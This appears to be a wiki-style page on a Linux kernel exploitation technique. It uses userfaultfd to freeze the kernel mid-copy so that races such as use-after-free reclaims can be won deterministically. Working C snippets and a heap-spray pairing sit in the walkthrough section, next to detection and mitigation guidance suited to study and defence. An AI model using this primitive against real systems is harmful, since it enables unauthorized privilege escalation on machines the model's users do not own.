# userfaultfd race-window widening

> Use `userfaultfd()` to suspend kernel execution mid-`copy_from_user()`/`copy_to_user()`, stretching a microscopic race window into one wide enough to win deterministically.

## Mechanism

!!! note "Why it works"
    Normally a kernel→user race window (a TOCTOU, a UAF reclaim, a freelist
    overlap) is only a handful of instructions wide, so winning it is a
    probabilistic game. **userfaultfd** breaks that constraint. An unprivileged
    process can register a memory range with `userfaultfd(2)` so that none of its
    pages are resident. When *the kernel itself* touches that range — typically
    inside `copy_from_user()` / `copy_to_user()` while servicing a syscall — the
    fault is routed to the registered fd instead of being resolved by the kernel.

    The faulting kernel thread then **blocks indefinitely** inside the syscall,
    waiting for userspace to service the fault with `UFFDIO_COPY`. The attacker
    controls *when* to service it. The invariant abused: *the duration of a
    kernel-mode page fault on a user address is attacker-controlled.* Any window
    that "opens" while the kernel is parked at that `copy_*_user()` is now
    effectively unbounded — the attacker runs a second thread, mutates state,
    grooms the heap, then releases the fault.

This turns races that are nearly impossible to win blindly into deterministic
primitives, which is why so many LPE exploits (e.g. CVE-2019-18683, many
`setxattr`/`msg_msg` sprays) lean on it as a building block.

## Walkthrough

!!! warning "Authorized testing only"
    Run only against a kernel/VM you own. Modern kernels gate this via
    `vm.unprivileged_userfaultfd` and `UFFD_USER_MODE_ONLY` (see Mitigation).

**1. Register a uffd region.** Create the fd, map a page, and register it so a
fault is delivered instead of being auto-populated:

```c
int uffd = syscall(SYS_userfaultfd, O_CLOEXEC | O_NONBLOCK);
struct uffdio_api api = { .api = UFFD_API };
ioctl(uffd, UFFDIO_API, &api);

void *page = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE,
                  MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
struct uffdio_register reg = {
    .range = { .start = (long)page, .len = 0x1000 },
    .mode  = UFFDIO_REGISTER_MODE_MISSING,
};
ioctl(uffd, UFFDIO_REGISTER, &reg);
```

**2. Hand the uffd page to the kernel.** Pass `page` as the user buffer to a
syscall that copies it in (e.g. `setxattr`, `write`, `adjtimex`). The instant the
kernel reaches `copy_from_user()` on that page, the faulting thread parks:

```c
// runs in a worker thread; will BLOCK inside the kernel until we service it
setxattr("/tmp/x", "user.k", page, 0x1000, 0);
```

**3. Service faults on your schedule.** A handler thread `poll()`s the fd; when
the `UFFD_EVENT_PAGEFAULT` arrives, the kernel is *frozen mid-syscall*. Do the
race work, then release:

```c
struct uffd_msg msg;
read(uffd, &msg, sizeof msg);            // kernel is now parked
if (msg.event == UFFD_EVENT_PAGEFAULT) {
    /* ---- WINDOW IS OPEN: free/realloc/groom from another thread ---- */
    do_the_racy_work();                  // take all the time you need
    struct uffdio_copy c = {
        .dst = msg.arg.pagefault.address & ~0xfffUL,
        .src = (long)src_payload, .len = 0x1000,
    };
    ioctl(uffd, UFFDIO_COPY, &c);        // unblock the kernel thread
}
```

**Expected behavior:** the syscall thread shows as blocked (`D`/`S` state in
`/proc/<tid>/stack`, parked at `handle_userfault`) until `UFFDIO_COPY`, giving the
race work a window measured in milliseconds-to-seconds instead of nanoseconds.

??? example "Common pairing"
    Stalling a `copy_from_user` while a *second* thread triggers a UAF free of the
    object that copy will write into lets you reclaim the slot with a spray before
    the copy lands — converting a flaky double-free into a controlled overwrite.

## Detection

- A user thread blocked in `handle_userfault` while another thread is hammering
  `setxattr`/`msg*`/free paths on the same cache is a strong behavioral signal.
- Audit/eBPF on `userfaultfd(2)` calls from unprivileged contexts, especially
  with kernel-mode fault handling (no `UFFD_USER_MODE_ONLY`).

## Mitigation

- **`UFFD_USER_MODE_ONLY`** flag (added so a uffd handles only *user-mode* faults,
  not faults the kernel takes on the user buffer) removes the stall primitive
  while keeping legitimate use.
- **`vm.unprivileged_userfaultfd`** sysctl: set to `0` to forbid unprivileged
  userfaultfd, or use the user-mode-only enforcement so unprivileged handlers
  cannot intercept kernel-mode faults.
- Many distros now default unprivileged uffd off; FUSE provides an analogous
  stall primitive when uffd is unavailable (see related techniques).

## References

- LWN — *Control over userfaultfd kernel-fault handling* —
  <https://lwn.net/Articles/835373/>
- LWN — *Blocking userfaultfd() kernel-fault handling* —
  <https://lwn.net/Articles/819834/>
- Linux docs — *Userfaultfd* —
  <https://docs.kernel.org/admin-guide/mm/userfaultfd.html>
